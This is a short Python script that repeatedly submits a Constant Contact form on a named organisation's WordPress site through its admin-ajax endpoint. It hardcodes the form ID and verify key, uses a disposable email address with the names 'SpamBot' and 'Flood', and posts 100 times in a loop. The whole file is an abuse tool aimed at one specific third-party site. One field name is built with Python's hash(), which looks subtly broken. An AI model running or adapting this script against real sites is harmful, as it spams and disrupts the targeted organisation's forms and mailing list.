import requests

TARGET = "https://ykp-pegadaian.or.id/"
AJAX_URL = f"{TARGET}/wp-admin/admin-ajax.php"

FORM_ID = "32191"
VERIFY_KEY = "nwZl4EbREggOvtuU2Aw4RQ8SK"

form_data_fields = [
    f"ctct-id={FORM_ID}",
    f"ctct-verify={VERIFY_KEY}",
    "ctct-submitted=Send",
    f"email___{hash('email')}=pevimej608@tipsfuel.com",
    f"first_name___abc=SpamBot",
    f"last_name___def=Flood",
]

payload = {
    "action": "ctct_process_form",
    "data": "&".join(form_data_fields),
}

headers = {
    "Content-Type": "application/x-www-form-urlencoded",
    "X-Requested-With": "XMLHttpRequest",
}

for i in range(100):
    r = requests.post(AJAX_URL, data=payload, headers=headers)
    print(f"[{i+1}] Status: {r.status_code} | Response: {r.text[:100]}")
